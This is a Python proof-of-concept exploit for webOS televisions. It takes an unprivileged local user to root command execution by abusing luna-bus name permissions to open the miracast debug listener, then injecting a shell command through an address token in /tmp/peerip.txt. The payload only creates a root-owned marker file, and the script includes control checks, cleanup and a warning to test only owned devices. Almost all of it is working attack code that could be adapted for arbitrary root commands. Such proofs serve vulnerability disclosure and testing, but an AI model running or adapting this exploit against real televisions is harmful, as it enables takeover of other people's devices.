#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""Unprivileged local user to root command execution through the miracast test listener.

Run this ON the television as any non-root user, with the platform's own
Python interpreter by its exact path (the hub resolves the caller's role
from /proc/<pid>/exe):

    /usr/bin/python3.8 local_chain.py     # webOS 8.3.x (W22O, W23O)
    /usr/bin/python3.10 local_chain.py    # builds that ship python3.10
    /usr/bin/python2.7 local_chain.py     # webOS 4.4.3, 4.10.2, 5.6.2

It uses only the standard library (ctypes) and the platform's own
libluna-service2 and GLib.

Steps:
  1. Control: register on the luna bus under a name no client-permission file
     grants, and call com.webos.service.miracast/debug {"debugNum": 8}. The
     hub must answer "Denied method call".
  2. Create /tmp/peerip.txt (exclusive create, owned by the caller) holding
     the address token  x';>MARKER;#  and the port 7236.
  3. Register under a name that holds the "private" group. With python3.8 or
     python3.10 (role type "regular", allowedNames ["*"]) the name is
     com.webos.app.miracast-<random>, which com.webos.app.miracast.app.json
     grants "private". With python2.7 (role com.webos.media.client.python.json,
     allowedNames ["com.webos.media.client.*"]) the name is
     com.webos.media.client.<random>, which
     com.webos.service.btaudiosnk.perm.json grants "private". Call debug
     {"debugNum": 8}. The root miracast service opens an unauthenticated
     listener on 0.0.0.0:2000.
  4. Connect to 127.0.0.1:2000 and send "start". The service reads the token
     into a single-quoted luna-send command and passes it to system() as root.
     The shell creates MARKER.
  5. Report MARKER's owner uid. 0 means the command ran as root.
  6. Clean up: debug {"debugNum": 9} plus one connection to wake the accept
     loop closes the listener; the script removes /tmp/peerip.txt. MARKER is
     owned by root in the sticky /tmp, so an unprivileged user cannot remove
     it; remove it as root afterwards.

The listener also accepts "start" from any host on the network once it is
open (step 4 then runs from that host); this script uses loopback.

Exit status: 0 the marker was created by uid 0, 1 the chain did not complete,
2 usage error or a precondition is not met. Run it only on a television you
own or may test.
"""

from __future__ import print_function

import binascii
import ctypes
import json
import optparse
import os
import socket
import subprocess
import sys
import time

LIBLS = "/usr/lib/libluna-service2.so.3"
LIBGLIB = "/usr/lib/libglib-2.0.so.0"
# interpreter -> prefix of a name that its role allows and that holds "private"
INTERPS = {
    "/usr/bin/python3.8": "com.webos.app.miracast-",
    "/usr/bin/python3.10": "com.webos.app.miracast-",
    "/usr/bin/python2.7": "com.webos.media.client.",
}
DEBUG_URI = "luna://com.webos.service.miracast/debug"
PEERIP = "/tmp/peerip.txt"
SIGMA_PORT = 2000
FIELD = 15          # the address field is 16 bytes including its terminator
HUB_DENIAL = "Denied method call"


def token_hex(n):
    try:
        raw = os.urandom(n)
    except NotImplementedError:
        import random
        raw = bytearray(random.getrandbits(8) for _ in range(n))
    return binascii.hexlify(bytes(raw)).decode()


def luna_call(name, uri, payload, timeout=8):
    """Register as NAME, make one call, return (registered, reply text or None)."""
    ls = ctypes.CDLL(LIBLS)
    g = ctypes.CDLL(LIBGLIB)

    class LSError(ctypes.Structure):
        _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                    ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                    ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                    ("magic", ctypes.c_ulong)]

    err = LSError()
    ls.LSErrorInit(ctypes.byref(err))
    sh = ctypes.c_void_p()
    if not ls.LSRegister(name.encode(), ctypes.byref(sh), ctypes.byref(err)):
        return False, (err.message or b"").decode("utf-8", "replace")
    g.g_main_loop_new.restype = ctypes.c_void_p
    loop = ctypes.c_void_p(g.g_main_loop_new(None, 0))
    ls.LSGmainAttach(sh, loop, ctypes.byref(err))
    ls.LSMessageGetPayload.restype = ctypes.c_char_p
    reply = []

    cb_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)

    def on_reply(_h, msg, _c):
        reply.append((ls.LSMessageGetPayload(msg) or b"").decode("utf-8", "replace"))
        g.g_main_loop_quit(loop)
        return True

    to_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)

    def on_timeout(_d):
        g.g_main_loop_quit(loop)
        return 0

    cb, to = cb_t(on_reply), to_t(on_timeout)
    tok = ctypes.c_ulong(0)
    if not ls.LSCallOneReply(sh, uri.encode(), payload.encode(), cb, None,
                             ctypes.byref(tok), ctypes.byref(err)):
        return True, None
    g.g_timeout_add_seconds(timeout, to, None)
    g.g_main_loop_run(loop)
    return True, (reply[0] if reply else None)


def interp():
    """The platform interpreter running this script, or None."""
    exe = os.path.realpath(sys.executable)
    return exe if exe in INTERPS else None


def arm(name, payload):
    """Run one luna call in a fresh process so each registration is separate."""
    proc = subprocess.Popen([interp(), os.path.abspath(__file__), "--arm", name, payload],
                            stdout=subprocess.PIPE, universal_newlines=True)
    out = proc.communicate()[0].strip()
    try:
        return json.loads(out.splitlines()[-1])
    except (ValueError, IndexError):
        return {"registered": None, "reply": out[-200:]}


def listening(port):
    want = ":%04X" % port
    try:
        with open("/proc/net/tcp") as f:
            for line in f.readlines()[1:]:
                p = line.split()
                if p[1].endswith(want) and p[3] == "0A":
                    return True
    except OSError:
        pass
    return False


def poke(data=b"", timeout=3.0):
    try:
        s = socket.create_connection(("127.0.0.1", SIGMA_PORT), timeout=timeout)
    except (OSError, socket.error):
        return False
    try:
        if data:
            s.sendall(data)
            time.sleep(1.0)
        return True
    except (OSError, socket.error):
        return False
    finally:
        s.close()


def compact(text):
    return "".join((text or "").split())


def main():
    if len(sys.argv) == 4 and sys.argv[1] == "--arm":
        registered, reply = luna_call(sys.argv[2], DEBUG_URI, sys.argv[3])
        print(json.dumps({"registered": registered, "reply": reply}))
        return 0

    # optparse, not argparse: the python2.7 of webOS 4.x/5.x ships no argparse
    ap = optparse.OptionParser(
        description="Unprivileged local user to root command through the miracast "
                    "test listener (run on the television).")
    ap.add_option("--marker", metavar="PATH",
                  help="file the root shell creates; default /tmp/M<3 hex>")
    ap.add_option("--wait", type="float", default=5.0, metavar="S",
                  help="seconds to wait for the marker after start")
    args, _ = ap.parse_args()

    marker = args.marker or "/tmp/M" + token_hex(2)[:3]
    token = "x';>%s;#" % marker
    if len(token) > FIELD:
        print("[-] address token %r is %d bytes; the field holds %d. Use a shorter "
              "--marker." % (token, len(token), FIELD))
        return 2
    if interp() is None:
        print("[-] run with %s by its exact path (now %s)"
              % (" or ".join(sorted(INTERPS)), sys.executable))
        return 2
    if not os.path.exists(LIBLS):
        print("[-] %s not found; run this on the television" % LIBLS)
        return 2
    print("[=] caller uid=%d gid=%d groups=%s exe=%s"
          % (os.getuid(), os.getgid(), os.getgroups(), interp()))
    if os.getuid() == 0:
        print("[-] running as root proves nothing; run as an unprivileged user")
        return 2
    if listening(SIGMA_PORT) or os.path.lexists(PEERIP) or os.path.lexists(marker):
        print("[-] port %d, %s or %s already present; clean up first"
              % (SIGMA_PORT, PEERIP, marker))
        return 2

    # 1. control
    control = "com.example.nogrant-" + token_hex(3)
    c = arm(control, '{"debugNum":8}')
    print("[1] control name %s: registered=%s reply=%s" % (control, c["registered"], c["reply"]))
    if HUB_DENIAL not in (c.get("reply") or ""):
        print("[-] the control was not refused by the hub; no conclusion can be drawn")
        if listening(SIGMA_PORT):
            arm(control, '{"debugNum":9}')
            poke()
        return 2
    print("    port %d listening: %s" % (SIGMA_PORT, listening(SIGMA_PORT)))

    name = INTERPS[interp()] + token_hex(3)
    created = False
    ok = False
    try:
        # 2. the peer file
        fd = os.open(PEERIP, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        created = True
        os.write(fd, ("%s\n7236\n" % token).encode())
        os.close(fd)
        st = os.stat(PEERIP)
        print("[2] %s uid=%d mode=%o token=%r (%d bytes)"
              % (PEERIP, st.st_uid, st.st_mode & 0o777, token, len(token)))

        # 3. granted name
        r = arm(name, '{"debugNum":8}')
        print("[3] name %s: registered=%s reply=%s" % (name, r["registered"], r["reply"]))
        time.sleep(1.0)
        opened = listening(SIGMA_PORT)
        print("    port %d listening on 0.0.0.0: %s" % (SIGMA_PORT, opened))
        if not ('"returnValue":true' in compact(r.get("reply")) and opened):
            print("[FAIL] the listener did not open")
            return 1

        # 4. start
        print("[4] sent start to 127.0.0.1:%d: %s" % (SIGMA_PORT, poke(b"start\n")))
        end = time.time() + args.wait
        while time.time() < end and not os.path.lexists(marker):
            time.sleep(0.2)

        # 5. result
        if os.path.lexists(marker):
            mst = os.lstat(marker)
            print("[5] %s exists: uid=%d gid=%d" % (marker, mst.st_uid, mst.st_gid))
            ok = mst.st_uid == 0
        else:
            print("[5] %s was not created" % marker)
            ok = False
    finally:
        # 6. cleanup
        if created:
            try:
                os.unlink(PEERIP)
            except OSError:
                pass
        arm(name, '{"debugNum":9}')
        poke()
        time.sleep(1.0)
        print("[6] port %d listening after debugNum 9: %s; %s removed: %s"
              % (SIGMA_PORT, listening(SIGMA_PORT), PEERIP, not os.path.lexists(PEERIP)))

    if ok:
        print("[PASS] uid %d made the root miracast service create %s as uid 0 "
              "(remove it as root)" % (os.getuid(), marker))
        return 0
    print("[FAIL] the marker was not created by uid 0")
    return 1


if __name__ == "__main__":
    sys.exit(main())
